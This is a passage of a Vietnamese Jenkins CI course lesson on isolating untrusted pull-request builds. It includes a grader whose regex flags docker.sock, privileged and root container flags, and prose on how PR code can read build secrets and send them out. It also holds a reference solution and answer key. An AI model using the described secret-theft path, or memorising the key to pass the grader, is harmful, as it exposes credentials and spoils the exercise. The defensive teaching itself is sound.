    &amp;&amp; pr.stages.every((s) =&gt; !s.voiToi.length &amp;&amp; s.node.name !== 'built-in')],
  [1, 'built-in có 0 executor', () =&gt; ct.doi.nodes.find((n) =&gt; n.name === 'built-in')?.executors === 0],
  [1, 'main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy', () =&gt;
    !main.hong &amp;&amp; main.stages.some((s) =&gt; laDeploy(s) &amp;&amp; s.node.labels.includes('deploy') &amp;&amp; s.voiToi.includes('deploy_key'))
    &amp;&amp; main.stages.every((s) =&gt; laDeploy(s) || !s.voiToi.length) &amp;&amp; !pr.stages.some(laDeploy)],
  [1, 'mọi ảnh build được ghim phiên bản', () =&gt; hopDung.length &gt; 0 &amp;&amp; hopDung.every(anhGhim)],
  [1, 'args không có docker.sock, privileged, root, mạng host', () =&gt;
    hopDung.length &gt; 0 &amp;&amp; tatCa.every((s) =&gt; !/docker&#92;.sock|--privileged|(-u|--user)[ =](root|0)&#92;b|--(network|net)[ =]host/.test(s.a.args))],
  [1, 'PR chạy trên máy dùng một lần, không chung volume với main', () =&gt;
    pr.stages.length &gt; 0 &amp;&amp; pr.stages.every((s) =&gt; s.node.ephemeral)
    &amp;&amp; !pr.stages.flatMap((s) =&gt; s.volume).some((v) =&gt; main.stages.flatMap((s) =&gt; s.volume).includes(v))],
  [1, 'smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000', () =&gt; {
    const smoke = tatCa.filter((s) =&gt; s.lenh.includes('ci/smoke.sh'));
    return smoke.length &gt; 0 &amp;&amp; smoke.every((s) =&gt; s.a.loai === 'dockerfile'
      &amp;&amp; coCurl(dockerfile(s)) &amp;&amp; chuCache(dockerfile(s)));
  }],
  [1, 'pod: tắt token, không root, không privileged/hostPath, ảnh ghim', () =&gt;
    pod.automountServiceAccountToken === false &amp;&amp; pod.securityContext?.runAsUser &gt; 0
    &amp;&amp; !(pod.volumes ?? []).some((v) =&gt; v.hostPath) &amp;&amp; pod.containers.every((c) =&gt; !c.securityContext?.privileged)
    &amp;&amp; congCu.every((c) =&gt; ghim(c.image))],
  [1, 'pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp', () =&gt;
    pod.containers.every((c) =&gt; c.resources?.requests?.cpu &amp;&amp; c.resources.requests.memory &amp;&amp; c.resources.limits?.memory)
    &amp;&amp; congCu.every((c) =&gt; c.command) &amp;&amp; pod.containers.every((c) =&gt; c.name !== 'jnlp' || (!c.command &amp;&amp; !c.args))],
];

let tong = 0;
TIEU_CHI.forEach(([diem, y, kiem], i) =&gt; {
  const dat = kiem();
  if (dat) tong += diem;
  console.log(&#96;&#36;{dat ? 'ĐẠT ' : 'HỎNG'} &#36;{i + 1}. (&#36;{dat ? diem : 0}/&#36;{diem}) &#36;{y}&#96;);
});
console.log(&#96;Tổng: &#36;{tong}/10&#96;);</code></pre>
<p>Chạy <code>node 02-cham.mjs ban-giao</code> trên bản bàn giao nguyên trạng:</p>
<div class="out">HỎNG 1. (0/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
HỎNG 2. (0/1) built-in có 0 executor
HỎNG 3. (0/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
HỎNG 4. (0/1) mọi ảnh build được ghim phiên bản
HỎNG 5. (0/1) args không có docker.sock, privileged, root, mạng host
HỎNG 6. (0/1) PR chạy trên máy dùng một lần, không chung volume với main
HỎNG 7. (0/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
HỎNG 8. (0/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
HỎNG 9. (0/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 0/10</div>
<p>Giới hạn bạn cần biết. Bộ chấm dựa trên mô phỏng và dò chữ. Cờ nguy hiểm viết kiểu khác, giấu trong biến, hay nằm trong một script <code>sh</code> đều lọt. Chiều ngược lại, nó có thể đánh trượt cách viết đúng mà nó không biết, chẳng hạn đặt chủ thư mục bằng <code>install -d -o node</code>. Nó không kiểm mạng đi ra, không kiểm pod trên cụm thật. 10/10 nghĩa là "qua chín phép kiểm này", không phải "đội máy đã an toàn".</p>

<h3>Sửa một dòng chưa đủ</h3>
<p>Phản xạ đầu tiên của người mới nghe câu "không build trên controller" là đặt <code>built-in</code> về 0 executor rồi báo xong. Máy soạn thử đúng một thay đổi đó:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   TREO ở stage "Test": không còn executor trống phù hợp

== PR-7 của người lạ, không sửa Jenkinsfile
   TREO ở stage "Test": không còn executor trống phù hợp

== PR của người lạ có sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key]

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key]
HỎNG 1. (0/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
ĐẠT  2. (1/1) built-in có 0 executor
HỎNG 3. (0/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
HỎNG 4. (0/1) mọi ảnh build được ghim phiên bản
HỎNG 5. (0/1) args không có docker.sock, privileged, root, mạng host
HỎNG 6. (0/1) PR chạy trên máy dùng một lần, không chung volume với main
HỎNG 7. (0/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
HỎNG 8. (0/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
HỎNG 9. (0/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 1/10</div>
<p>Controller đã được che, nhưng giờ pipeline <strong>treo</strong>: nó giữ chỗ duy nhất của <code>agent1</code> rồi đứng chờ chính chỗ đó. Trên Jenkins thật, build sẽ nằm chờ cho tới khi <code>timeout</code> cắt. Đây là kiểu tự khoá mình đã gặp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>. Và đáng ngại hơn: nếu ai đó "chữa" bằng cách tăng executor cho <code>agent1</code>, test của PR sẽ chạy ngay trên máy giữ khoá deploy.</p>

<h3>Gợi ý ba bậc: đọc từng bậc một</h3>
<p>Tự làm ít nhất 20 phút rồi mới đọc bậc 1. Xong mỗi bậc thì quay lại thử.</p>
<p><strong>Bậc 1 — hướng nghĩ</strong></p>
<ul>
<li>Chia mã thành hai loại: đã gộp vào <code>main</code>, và chưa gộp. Mỗi loại cần máy nào? Deploy cần máy nào?</li>
<li>Với mỗi máy, hỏi: "nếu mã xấu chạy ở đây, nó lấy được gì, để lại được gì?".</li>
<li>Pipeline có cần giữ một máy suốt từ đầu đến cuối không?</li>
</ul>
<p><strong>Bậc 2 — chỗ cần nhìn</strong></p>
<ul>
<li>Pipeline không giữ máy nào ở đầu thì mỗi stage tự xin, và trả chỗ khi xong.</li>
<li>Ba loại máy cần ba label khác nhau. Máy cho mã chưa gộp không có khoá và dùng một lần.</li>
<li>Hai stage chạy trên hai máy khác nhau thì tệp không tự đi theo: nhớ cặp bước cất và lấy lại tệp ở bài 3.1.</li>
<li>Dockerfile CI phải tạo sẵn thư mục cache và đổi chủ cho uid của agent.</li>
</ul>
<p><strong>Bậc 3 — gần lời giải</strong></p>
<ul>
<li><code>agent none</code> ở đầu. Ba stage: <code>when { not { branch 'main' } }</code> trên label <code>untrusted</code>; <code>branch 'main'</code> trên label <code>build</code>; deploy trên label <code>deploy</code>.</li>
<li>Đặt <code>beforeAgent true</code> để Jenkins xét <code>when</code> trước khi xin máy.</li>
<li><code>stash</code> gói ở stage build, <code>unstash</code> ở stage deploy.</li>
<li><code>trust</code> đổi sang mức khuyên dùng hoặc <code>Nobody</code>.</li>
</ul>

<h3>Đưa lên Jenkins thật của bạn</h3>
<p>Bộ chấm xanh mới là nửa đường. Lab chỉ có một agent thật, nên để thấy pipeline đi đúng, thêm ba nhãn <code>untrusted</code>, <code>build</code>, <code>deploy</code> cho <code>agent1</code> (Manage Jenkins → Nodes → agent1 → Configure, giữ nhãn <code>linux</code>). <strong>Việc này chỉ kiểm đường đi, không kiểm cô lập</strong>: cô lập cần máy tách thật. Xong bài nhớ gỡ ba nhãn nếu không dùng. Bật daemon Docker của bài 3.1, rồi đứng trong <code>jgc-lab/labflow</code> với cây Git sạch:</p>
<pre><code class="language-bash">git switch -c moc-3
mkdir -p ci-agent
cp ../b34/loi-giai/Jenkinsfile Jenkinsfile        # hoặc bản của bạn trong ban-giao/
cp ../b34/loi-giai/ci-agent/Dockerfile ci-agent/Dockerfile
cp ../b34/ban-giao/ci/dong-goi.sh ../b34/ban-giao/ci/deploy-gia.sh ci/
cp ../b34/ban-giao/package-lock.json .
git add Jenkinsfile ci-agent ci package-lock.json
git commit -m "moc 3: agent Docker, tach may theo muc tin cay"
git push -u origin moc-3</code></pre>
<p>Mở job Multibranch <code>labflow-nhanh</code> (tạo ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">bài 1.4</a>) và quét nhánh.</p>
<p><strong>Đừng đi tìm mục Trust trong job này, nó không có.</strong> Job ở bài 1.4 dùng nguồn <strong>Git</strong> thường trỏ vào repo GitLab: nguồn đó chỉ thấy nhánh, không tạo build <code>PR-n</code>. Mục Trust nói trong lab thuộc plugin GitHub Branch Source; plugin GitLab Branch Source cũng có mục Trust (trong <em>Discover merge requests from forks</em>), với các mức tên khác: Members, Trusted Members, Everyone, Nobody.</p>
<table><thead><tr><th>Điều cần kiểm</th><th>Job <code>labflow-nhanh</code> kiểm được?</th><th>Trong lab được kiểm bằng</th></tr></thead><tbody>
<tr><td>Nhánh khác <code>main</code> đi vào stage trên label <code>untrusted</code></td><td>Được</td><td>Build thật của nhánh <code>moc-3</code></td></tr>
<tr><td>PR từ fork được dùng Jenkinsfile của ai (Trust)</td><td>Không</td><td>Chỉ mô phỏng (<code>trust</code> trong <code>doi-agent.yaml</code>)</td></tr>
<tr><td>Build <code>PR-n</code>, điều kiện <code>changeRequest</code></td><td>Không</td><td>Chỉ mô phỏng (lượt <code>PR-7</code>)</td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins và không đẩy lên dịch vụ ngoài) — trên máy bạn, cần thấy:</strong> trên nhánh <code>moc-3</code> chỉ stage <code>Kiem ma chua gop</code> chạy, hai stage của <code>main</code> bị bỏ qua; log có bước dựng ảnh từ <code>ci-agent</code> rồi bật container; test và smoke xanh. Nếu build đứng chờ, đọc lý do trong Console Output: thường là chưa gắn nhãn <code>untrusted</code>. <strong>Đạt khi:</strong> bạn ghi được số build xanh vào <code>docs/agent.md</code>.</p></div>

<h3>Góc kẻ xấu: bản 10/10 còn hở chỗ nào</h3>
<p>Ba chỗ bộ chấm không chặn được, và bạn phải nói được.</p>
<ul>
<li><strong>Người đẩy được nhánh vào repo vẫn tự chọn máy.</strong> Dòng cuối của bản đồ lời giải (bên dưới) cho thấy họ chọn được <code>agent-deploy</code>. Label không phải quyền. Rào phải nằm ngoài Jenkinsfile họ sửa được. Cách làm nằm ngay dưới danh sách này.</li>
<li><strong>Dockerfile của PR cũng là mã của PR.</strong> <code>agent { dockerfile }</code> dựng ảnh từ tệp trong workspace (thư mục làm việc). Người lạ sửa dòng <code>RUN</code> là lệnh của họ được chạy ngay trong lúc daemon của máy <code>agent-pr</code> dựng ảnh. Vì vậy máy đó phải dùng một lần và không chứa gì quý.</li>
<li><strong>Tag ảnh có thể đổi nội dung.</strong> Ghim <code>node:22-bookworm-slim</code> tốt hơn <code>node</code>, nhưng tag vẫn di chuyển được; digest (mã băm nội dung ảnh) thì không, xem <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>. Bên GitHub Actions đã có sự cố thật cùng loại bài học: <code>tj-actions/changed-files</code> (CVE-2025-30066, tháng 3/2025) bị chèn mã làm lộ bí mật trong log CI, và lời khuyên rút ra là ghim action theo SHA (mã định danh commit).</li>
</ul>
<p><strong>Rào cho khoá deploy.</strong> Lời giải để stage deploy chung pipeline multibranch cho gọn, nên chưa có rào này. Bẫy hay gặp là chuyển khoá thành credential (bí mật Jenkins cất hộ) rồi đặt vào folder của chính job multibranch. Job multibranch là một folder chứa job con của mọi nhánh, nên nhánh nào cũng dùng được credential đó. Đặt ở global (toàn Jenkins) cũng vậy.</p>
<table><thead><tr><th>Đặt credential ở</th><th>Jenkinsfile của một nhánh bất kỳ dùng được?</th></tr></thead><tbody>
<tr><td>Global</td><td>Được</td></tr>
<tr><td>Folder của job multibranch, hoặc folder cha của nó</td><td>Được</td></tr>
<tr><td>Folder riêng chỉ chứa job deploy</td><td>Không</td></tr>
</tbody></table>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">folder labflow-ci</span><span class="lz-v">Job multibranch: test và đóng gói. Không có credential deploy. Người đẩy nhánh sửa được Jenkinsfile ở đây.</span></div><div class="lz-layer"><span class="lz-k">folder labflow-deploy</span><span class="lz-v">Job deploy riêng và credential deploy. Người đẩy nhánh không sửa được định nghĩa job: pipeline và script deploy lấy từ nơi họ không có quyền ghi.</span></div></div>
<p>Ví dụ: một đồng đội đẩy nhánh <code>thu</code> với Jenkinsfile gọi đúng ID của khoá deploy. Khoá nằm ở <code>labflow-deploy</code> thì job con của nhánh đó không tìm thấy credential và build đỏ. Muốn rào có tác dụng, phải làm đủ: tách deploy thành job riêng ở folder riêng; không cho người đẩy nhánh sửa định nghĩa của job đó; chỉ đặt credential ở folder đó; và bỏ tệp khoá khỏi <code>agent-deploy</code>, vì tệp còn nằm trên máy thì nhánh chọn label <code>deploy</code> vẫn đọc được. Còn phải kiểm ai được kích hoạt job deploy và nó nhận gói từ đâu: giấu được khoá chưa chắc đã chặn được việc bấm deploy. Một Jenkins riêng cho deploy là rào mạnh hơn. Cách tạo credential học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">bài 4.2</a>.</p>
<p>Chiều mạng đi ra cũng không nằm trong bốn tệp này. Máy chạy mã chưa gộp vẫn nên chỉ gọi được tới những đích cần, như đã làm ở bài 3.3.</p>

<h3>Với cuongthai.com thì sao</h3>
<p>cuongthai.com build ảnh Docker ở máy nhà, VPS (máy chủ ảo thuê) chỉ kéo về và tráo; GitHub Actions chỉ chạy lint và typecheck (soát lỗi viết mã và lỗi kiểu). Một người, một đường deploy: chưa cần ba nhóm máy. Nhưng một bài học của lab đã có giá thật ở đó. Ngày 18/08/2026, ảnh backend được dựng bằng nhầm Dockerfile (nền Alpine/musl trong khi engine Prisma là bản glibc): build xanh, đẩy xanh, tráo xanh, rồi backend khởi động lại liên tục và API trả 502 khoảng bảy phút. Liên hệ với lab: test xanh trong ảnh <code>ci-agent</code> chỉ nói mã chạy được <em>trong ảnh CI</em>. Ảnh đem đi chạy là ảnh khác, do Dockerfile khác, phải được kiểm riêng. Nhiều nhóm máy đáng dựng khi có người ngoài gửi PR, hoặc nhiều đội dùng chung hệ thống build.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Danh sách máy, label và plugin do người vận hành Jenkins quản; đội dự án xin label chứ không tự gắn.</li>
<li>Dockerfile CI và pod template nằm trong repo hoặc repo dùng chung, sửa qua review (đọc duyệt) như mã.</li>
<li>Máy cho PR tách khỏi máy phát hành; khoá production không nằm trong tầm job build PR.</li>
<li>Intern (thực tập sinh) hay được giao: "build treo ở hàng đợi", "pipeline đỏ sau khi đổi ảnh", "chuyển job sang agent Docker". Đừng tự thêm <code>docker.sock</code> hay đổi label sang máy deploy để cho xanh; hỏi người phụ trách trước.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/fresher) "Agent online mà build đứng ở hàng đợi, em xem gì?"</strong></p>
<p><em>Trả lời mẫu:</em> đọc lý do chờ; kiểm label có máy nào mang không, máy đó còn executor không, và pipeline có đang giữ một chỗ rồi xin thêm chỗ nữa không. <em>Đào sâu:</em> "vì sao tăng executor không phải lúc nào cũng đúng?" Vì nó có thể cho hai việc không nên ở chung chạy chung máy. <em>Lỗi hay gặp:</em> khởi động lại Jenkins trước khi đọc.</p>
<p><strong>2. (Intern/fresher) "Chạy trong container rồi thì mã xấu còn làm gì được?"</strong></p>
<p><em>Trả lời mẫu:</em> đọc biến môi trường của build, <strong>kể cả credential được cấp cho stage</strong>; đọc và ghi workspace, ghi volume cache, gọi mạng; nếu có <code>docker.sock</code> hoặc privileged thì với tới cả máy. Đứng đầu là biến môi trường: plugin Docker Pipeline chuyển biến của build vào container, nên bí mật mà pipeline bơm vào stage (bằng <code>environment</code> hay <code>withCredentials</code>) có mặt ngay trong đó. Một dòng <code>env</code> trong script test là đọc được, rồi gửi đi qua mạng. Việc Jenkins che bí mật thành <code>****</code> trong log không ngăn mã đọc giá trị. Vì vậy <strong>đừng cấp credential cho stage chạy mã chưa gộp</strong>. <em>Đào sâu:</em> "ai quyết định cờ <code>docker run</code>?" Người viết <code>args</code> trong Jenkinsfile. <em>Lỗi hay gặp:</em> coi container như máy ảo, hoặc nghĩ container không thấy bí mật của pipeline.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Stage được cấp credential</span><span class="lz-d">Giá trị thành biến môi trường của build.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Biến đi vào container</span><span class="lz-d">Docker Pipeline chuyển tiếp cho các lệnh chạy bên trong.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Mã chưa gộp đọc và gửi đi</span><span class="lz-d">Không cần docker.sock hay privileged.</span></div></div>
<p><strong>3. (1–2 năm) "Vì sao đặt <code>agent none</code> cho pipeline này?"</strong></p>
<p><em>Trả lời mẫu:</em> mỗi chặng cần một loại máy khác nhau; không giữ máy ở đầu thì không tự khoá executor, và mỗi chặng chỉ nằm đúng vùng của nó. <em>Đào sâu:</em> "mất gì?" Workspace không còn chung, phải <code>stash</code> hoặc lưu artifact (tệp kết quả); mỗi lần xin máy có thể phải chờ. <em>Lỗi hay gặp:</em> quên rằng tệp không tự sang máy khác.</p>
<p><strong>4. (3+ năm) "Pipeline của em đã đẩy mã chưa gộp sang máy riêng. Như vậy đủ chưa?"</strong></p>
<p><em>Trả lời mẫu:</em> chưa. Điều kiện và label nằm trong tệp mà người được tin sửa được; cần rào ở cài đặt: phạm vi credential, giới hạn job lên node, mạng ra, review. <em>Đào sâu:</em> "rào nào còn đứng nếu một tài khoản có quyền ghi bị chiếm?" Rào nằm ngoài repo. <em>Lỗi hay gặp:</em> dựa hết vào <code>when</code>.</p>

<h3>🛠 Mốc dự án 3: agent Docker cho đề tài của bạn</h3>
<p>Ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài 0.8</a> bạn đã chọn đề tài cho dự án xuyên suốt. Mốc này đưa Jenkinsfile của Mốc 2 vào agent Docker do chính bạn mô tả.</p>
<table><thead><tr><th>Đề tài</th><th>Ảnh CI gợi ý</th><th>Cache đáng giữ</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td><code>node:22-bookworm-slim</code> thêm <code>curl</code></td><td>Cache tải gói npm</td></tr>
<tr><td>API đồ án SDN302</td><td>Node 22; thêm gói hệ thống mà test cần</td><td>Cache npm</td></tr>
<tr><td>Dịch vụ Spring Boot</td><td><code>maven:3.9.9-eclipse-temurin-21</code>, tạo sẵn thư mục kho thư viện</td><td>Local repository của Maven</td></tr>
<tr><td>Web Next.js</td><td>Node 22; đo RAM khi build trước khi đặt limit</td><td>Cache npm</td></tr>
<tr><td>React Native (MMA301)</td><td>Node 22 cho lint và test; chưa build ứng dụng ở mốc này</td><td>Cache npm</td></tr>
<tr><td>Đề tài tự chọn</td><td>Ảnh chính thức của ngôn ngữ, ghim phiên bản</td><td>Thư mục tải thư viện</td></tr>
</tbody></table>
<p>Lưu ý về Trust: nếu job của bạn dùng nguồn Git thường như <code>labflow-nhanh</code>, mốc này chỉ kiểm được đường đi theo nhánh, không kiểm được Trust hay PR từ fork (xem mục "Đưa lên Jenkins thật của bạn"). Ghi điều đó vào đoạn "chỗ chưa cô lập thật".</p>
<p><strong>Đầu ra nộp</strong> (nhánh <code>moc-3</code> của repo đề tài):</p>
<ul>
<li><code>ci-agent/Dockerfile</code> và <code>Jenkinsfile</code> dùng <code>agent { dockerfile }</code>.</li>
<li><code>docs/agent.md</code> có bảng ba dòng (mã chưa gộp, build <code>main</code>, deploy), mỗi dòng ghi: máy hoặc label, ảnh, khoá được thấy, volume, được gọi ra đâu.</li>
<li>Một đoạn "chỗ chưa cô lập thật", ví dụ "cả ba label đang nằm trên một máy".</li>
</ul>
<div class="callout ok"><p><strong>Đạt khi:</strong> build chạy trong ảnh dựng từ Dockerfile của bạn và xanh hai lần liền; không cờ <code>args</code> nào nằm trong danh sách cấm ở yêu cầu 5; ảnh ghim phiên bản; cột khoá của dòng "mã chưa gộp" để trống; tệp không chứa giá trị bí mật nào.</p></div>
<p>Muốn đổi hay đăng ký lại đề tài dự án cuối khoá thì ghi vào đầu <code>docs/agent.md</code> kèm lý do.</p>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Bộ chấm bị lừa được không? Giấu <code>docker.sock</code> sao cho vẫn 10/10, rồi viết thêm phép kiểm bắt nó.</li>
<li>Thêm vào <code>doi-agent.yaml</code> trường <code>onlyJobs</code> cho máy deploy, và dạy <code>01-ban-do.mjs</code> rằng job khác không được chọn máy đó. Viết rõ: trên Jenkins thật, thứ gì đóng vai rào này?</li>
<li>Chạy bản <code>Jenkinsfile.k8s</code> (ở lời giải) trên cụm kind của bài 3.2, và tính xem hạn mức namespace của bài đó cho mấy pod chạy cùng lúc với pod mới.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Đây là một lời giải, không phải lời giải duy nhất. Lưu các tệp vào <code>b34/loi-giai/</code> theo đúng cấu trúc con.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">built-in (0 executor)</span><span class="lz-v">Điều phối, giữ dữ liệu Jenkins. Không chạy lệnh build nào.</span></div><div class="lz-layer"><span class="lz-k">agent-pr (untrusted)</span><span class="lz-v">Mã chưa gộp. Dùng một lần, không khoá, không volume chung.</span></div><div class="lz-layer"><span class="lz-k">agent-build (build)</span><span class="lz-v">Mã đã gộp vào main. Có volume cache riêng.</span></div><div class="lz-layer"><span class="lz-k">agent-deploy (deploy)</span><span class="lz-v">Giữ khoá deploy. Chỉ lấy gói đã build rồi deploy.</span></div></div>
<p><code>loi-giai/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent none
  options {
    timeout(time: 15, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  stages {
    stage('Kiem ma chua gop') {
      when {
        beforeAgent true
        not { branch 'main' }
      }
      agent {
        dockerfile {
          dir 'ci-agent'
          label 'untrusted'
        }
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
      }
    }
    stage('Kiem va dong goi main') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent {
        dockerfile {
          dir 'ci-agent'
          label 'build'
          args '-v labflow-npm-main:/npm-cache'
        }
      }
      environment {
        npm_config_cache = '/npm-cache'
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
        sh './ci/dong-goi.sh'
        stash name: 'goi', includes: 'dist/*.tgz'
      }
    }
    stage('Deploy staging') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent { label 'deploy' }
      environment {
        DICH = 'staging'
      }
      steps {
        unstash 'goi'
        sh './ci/deploy-gia.sh'
      }
    }
  }
}</code></pre>
<p><code>loi-giai/ci-agent/Dockerfile</code>, <code>loi-giai/doi-agent.yaml</code>, <code>loi-giai/ci/pod.yaml</code>:</p>
<pre><code class="language-text">FROM node:22-bookworm-slim
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
RUN mkdir -p /npm-cache &amp;&amp; chown 1000:1000 /npm-cache</code></pre>
<pre><code class="language-yaml"># Hồ sơ đội máy của lab. Định dạng TỰ ĐẶT cho bài này, KHÔNG phải JCasC.
trust: From users with Admin or Write permission
nodes:
  - name: built-in
    executors: 0
    labels: [built-in]
    docker: false
    ephemeral: false
    secrets: [master.key, credentials.xml]
  - name: agent-pr
    executors: 1
    labels: [untrusted]
    docker: true
    ephemeral: true
    secrets: []
  - name: agent-build
    executors: 1
    labels: [build]
    docker: true
    ephemeral: false
    secrets: []
  - name: agent-deploy
    executors: 1
    labels: [deploy]
    docker: false
    ephemeral: false
    secrets: [deploy_key]</code></pre>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsUser: 1000
  containers:
    - name: jnlp
      resources:
        requests: { cpu: 100m, memory: 256Mi }
        limits: { memory: 512Mi }
    - name: node
      image: node:22-bookworm
      command: ["sleep"]
      args: ["99d"]
      resources:
        requests: { cpu: 500m, memory: 512Mi }
        limits: { memory: 1Gi }</code></pre>
<p>Bản Jenkinsfile cho cụm, <code>loi-giai/Jenkinsfile.k8s</code> (không được chấm; nó chỉ test, chưa tách vùng):</p>
<pre><code class="language-text">pipeline {
  agent {
    kubernetes {
      yamlFile 'ci/pod.yaml'
      defaultContainer 'node'
    }
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<p>(Không chạy trên Jenkins, Docker hay cụm thật trong bài.) Vài lựa chọn đáng giải thích:</p>
<ul>
<li>"Chưa gộp" được viết là <code>not { branch 'main' }</code>, nên cả nhánh tính năng lẫn PR đều vào vùng không tin cậy.</li>
<li>Vùng không tin cậy cố ý <strong>không có cache</strong>. Có volume thì PR trước ghi được thứ PR sau sẽ đọc. Chậm hơn là cái giá chấp nhận được.</li>
<li>Smoke dùng cùng ảnh với test, vì ảnh <code>-slim</code> trần không có <code>curl</code>.</li>
<li>Khoá giả vẫn đang là tệp trên máy deploy. Đó là bước trung gian; chương 4 chuyển nó vào kho credential.</li>
</ul>
<p>Bản đồ của lời giải, chạy trên máy soạn:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   Kiem va dong goi main -&gt; agent-build (trong container)
      khoá với tới: không | volume: labflow-npm-main
   Deploy staging -&gt; agent-deploy (thẳng trên máy)
      khoá với tới: deploy_key

== PR-7 của người lạ, không sửa Jenkinsfile
   Kiem ma chua gop -&gt; agent-pr (trong container)
      khoá với tới: không

== PR của người lạ có sửa Jenkinsfile
   bản sửa bị bỏ qua: dùng Jenkinsfile của nhánh đích (script trong ci/ vẫn là của PR)

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent-pr[không khoá] agent-build[không khoá] agent-deploy[deploy_key]</div>
<p>Và bộ chấm:</p>
<div class="out">ĐẠT  1. (2/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
ĐẠT  2. (1/1) built-in có 0 executor
ĐẠT  3. (1/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
ĐẠT  4. (1/1) mọi ảnh build được ghim phiên bản
ĐẠT  5. (1/1) args không có docker.sock, privileged, root, mạng host
ĐẠT  6. (1/1) PR chạy trên máy dùng một lần, không chung volume với main
ĐẠT  7. (1/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
ĐẠT  8. (1/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
ĐẠT  9. (1/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 10/10</div>
<p>Các tệp YAML của bài đã được đọc lại bằng <code>js-yaml</code>, các script shell qua <code>shellcheck</code> thật:</p>
<div class="out">ban-dau/doi-agent.yaml: đọc được; khoá cấp cao: trust, nodes
ban-dau/ci/pod.yaml: đọc được; khoá cấp cao: apiVersion, kind, spec
loi-giai/doi-agent.yaml: đọc được; khoá cấp cao: trust, nodes
loi-giai/ci/pod.yaml: đọc được; khoá cấp cao: apiVersion, kind, spec
shellcheck 5 script: 0 cảnh báo</div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Dựng thư mục thử: <code>rm -rf thu &amp;&amp; cp -R ban-giao thu &amp;&amp; cp -R loi-giai/. thu/</code>. Trong <code>thu/Jenkinsfile</code> đổi <code>label 'untrusted'</code> thành <code>label 'build'</code>. Đoán mất tiêu chí nào, rồi chạy <code>node 02-cham.mjs thu</code>.</li>
<li>Chép lại lời giải (lệnh ở bước 1), đổi <code>trust</code> trong <code>thu/doi-agent.yaml</code> thành <code>Everyone</code>. Chạy cả bộ chấm lẫn bản đồ.</li>
<li>Chép lại lời giải, đổi <code>agent none</code> thành <code>agent { label 'build' }</code>. Đoán xem lượt <code>main</code> ra sao.</li>
<li>Nếu có Docker, gõ từng dòng sau để thấy "container mới" khác "máy mới":
<pre><code class="language-bash">docker run --rm node:22-bookworm-slim sh -c 'echo dau-vet &gt; /tmp/dau'
docker run --rm node:22-bookworm-slim sh -c 'cat /tmp/dau || echo sach'
docker run --rm -v jgc34-thu:/giu node:22-bookworm-slim sh -c 'echo dau-vet &gt; /giu/dau'
docker run --rm -v jgc34-thu:/giu node:22-bookworm-slim cat /giu/dau
docker volume rm jgc34-thu</code></pre></li>
<li>Viết ba câu cho mentor: bản bàn giao nguy hiểm nhất ở đâu, bạn sửa gì, còn hở gì.</li>
